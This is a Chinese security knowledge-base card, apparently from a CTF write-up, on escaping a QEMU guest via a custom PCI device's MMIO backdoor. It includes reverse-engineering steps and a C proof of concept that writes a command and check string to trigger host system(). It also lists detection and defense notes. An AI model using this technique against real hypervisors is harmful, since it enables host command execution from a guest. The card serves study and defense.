---
id: binary-pwn-sandbox-escape-qemu-custom-device-mmio-backdoor-command
title: QEMU 自定义 PCI 设备 MMIO 后门：寄存器协议写命令，读寄存器触发宿主 system
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: qemu-custom-device-mmio-backdoor-system
tags:
- qemu
- virtualization
- escape
- pci
- mmio
- backdoor
- sandbox-escape
- pwn
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1209
  verified_at: '2026-12-14T03:21:54+08:00'
  notes: 已对照原文与14张图片核对：rfid 设备 strings/class_init/mmio_ops 定位、功能号寄存器协议、wwssadadBABA 校验串与宿主弹计算器截图均一致
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-qemu-custom-device-mmio-backdoor-command/
draft: false
kb_aliases:
- QEMU 设备后门
- rfid 设备逃逸
- MMIO 后门触发
- resource0 mmap 逃逸
- qemu mmio_ops 逆向
---

## 一句话结论

当 QEMU 以 `-device <name>` 加载自定义 PCI 设备、且设备 MMIO 回调里留有"按寄存器组合写入→触发宿主命令"的后门逻辑时，guest 内 root 可 mmap `/sys/devices/pci.../resource0`，按设备寄存器协议设置状态（本例：功能号 0-5 逐字节拼出 12 字节校验串 `wwssadadBABA`，功能号 6 逐字节写命令串），最后读一次寄存器触发 `system(command)`，命令在宿主 qemu 进程执行，完成 VM→宿主的逃逸。本文设备是挑战自定义的后门设备（非通用 QEMU CVE），但"从 `-device` 参数到 mmio_ops 再到触发"的逆向与利用流程可复用于同类自定义设备分析。

## 原理

- QEMU 的设备模型运行在宿主用户态的 qemu 进程里；`memory_region_init_io` 注册的 MMIO read/write 回调在宿主进程上下文执行，回调里的 `system()` 就是宿主命令执行。
- 无符号时从启动参数 `-device rfid` 得知设备名；用 strings 找 `rfid_class_init`、`rfid-mmio`、源文件名等锚点，按 QOM class_init 的赋值定位 realize 函数，再按 `memory_region_init_io(..., ops, ..., name, size)` 的参数顺序找到 `rfid_mmio_ops`，其前两个函数指针即 read/write 回调。
- 本例 `rfid_mmio_read`：当 `((addr>>20)&0xF) != 15` 时，把全局 `input` 与固定串 `wwssadadBABA` 比较，相等则 `system(command)`。
- 本例 `rfid_mmio_write`：`(addr>>20)&0xF` 为功能号、`(addr>>16)&0xF` 为下标；功能 0-5 分别把 `w`、`s`、`a`、`d`、`A`、`B` 写入 `input[idx]`；功能 6 把写入值按 `(unsigned short)addr` 偏移写进 `command` 缓冲区。
- 因此按协议拼好校验串与命令串，再读一次触发地址，即可让宿主执行任意命令（本文以弹出计算器验证）。

## 触发条件

- QEMU 启动参数包含自定义设备（如 `-device rfid,id=vda`），guest 可访问对应 PCI 设备。
- guest 内 root 可 mmap `/sys/devices/pci0000:00/0000:00:04.0/resource0`（MMIO BAR）。
- 设备 MMIO 回调中存在可被 guest 触发的后门/命令执行路径（本例为固定校验串 + 命令缓冲区）。
- 宿主 qemu 进程可执行 system（未启用限制性 sandbox）。

## 利用步骤

1. 从 QEMU 启动脚本拿到设备名（`-device rfid`），在二进制中 strings 搜索 `rfid_class_init`、`rfid-mmio`、源文件名等锚点。
2. 定位 class_init：其中给 realize 函数指针赋值（`pci_rfid_realize`）；realize 调用 `memory_region_init_io(..., rfid_mmio_ops, ..., "rfid-mmio", size)`。
3. 解析 ops 结构：前两个函数指针为 mmio_read/mmio_write；反编译得到寄存器协议（功能号、下标、命令缓冲区写入方式）。
4. 在 guest 内打开并 mmap resource0（本文 0x1000000 大小），封装 `mmio_write(choice, idx, value)` / `mmio_read(addr)`。
5. 按协议写入命令串与校验串：功能 6 逐字节写入 `gnome-calculator`；功能 0-5 按下标拼出 `wwssadadBABA`。
6. 读一次触发地址（本文 `mmio_read(1<<20)`）触发 `system(command)`，宿主弹出计算器即逃逸成功。
7. 调试：QEMU 加 `-s`/`-gdb tcp::1234`，宿主 gdb `target remote`，必要时 `add-symbol-file` 加载设备符号核对结构偏移。

## PoC

```c
// 打开并映射设备 MMIO BAR
int fd = open("/sys/devices/pci0000:00/0000:00:04.0/resource0", O_RDWR | O_SYNC);
unsigned char *mmio = mmap(0, 0x1000000, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);

// 功能号 6：按 (unsigned short)addr 偏移逐字节写命令串
const char *cmd = "gnome-calculator";
for (int i = 0; cmd[i]; i++)
    *(volatile uint64_t *)(mmio + ((6 & 0xf) << 20) + i) = (uint64_t)cmd[i];

// 功能号 0-5：按下标拼出校验串 wwssadadBABA
uint64_t seq[12][2] = {{0,0},{0,1},{1,2},{1,3},{2,4},{3,5},
                       {2,6},{3,7},{5,8},{4,9},{5,10},{4,11}};
for (int i = 0; i < 12; i++)
    *(volatile uint64_t *)(mmio + ((seq[i][0] << 20) | (seq[i][1] << 16))) = 0;

// 读触发地址：((addr>>20)&0xf)!=15 时比较 input，命中即 system(command)
volatile uint64_t r = *(volatile uint64_t *)(mmio + (1 << 20));
```

（寄存器含义来自对设备的逆向；命令串与校验串为本文设备协议。）

## 变体与关联

- 真实设备漏洞（越界写/函数指针劫持）见 [[binary-pwn-sandbox-escape-qemu-pci-mmio-oob-function-pointer-escape]]、[[binary-pwn-sandbox-escape-qemu-vexx-cmb-offset-oob-timer-callback-escape]]；本卡是设备逻辑后门（无内存破坏）。
- 同一套 MMIO 分析流程可迁移到其他 `-device` 自定义设备；无源码时按 class_init → realize → mmio_ops 的顺序定位。
- 关联 QEMU monitor/semihosting 等宿主访问入口卡：[[binary-pwn-sandbox-escape-qemu-monitor-stdio-ctrl-a-c-host-access]]。
- 边界：设备被移除、校验串或命令协议不同、guest 无 root、BAR 不可映射、宿主 sandbox 限制系统调用时失效。

## 检测与防御

- 防御：生产 hypervisor 不使用来路不明的自定义设备；QEMU 加 `-sandbox`/seccomp 限制宿主系统调用；设备代码避免在 MMIO 回调中执行命令；对 guest 隐藏不需要的 PCI 设备。
- 检测：guest 内对 `/sys/devices/.../resource0` 的 mmap 与异常 MMIO 写序列；qemu 进程异常执行 shell/计算器等子进程；审计自定义设备源码中"字符串比较后接 system"的模式。
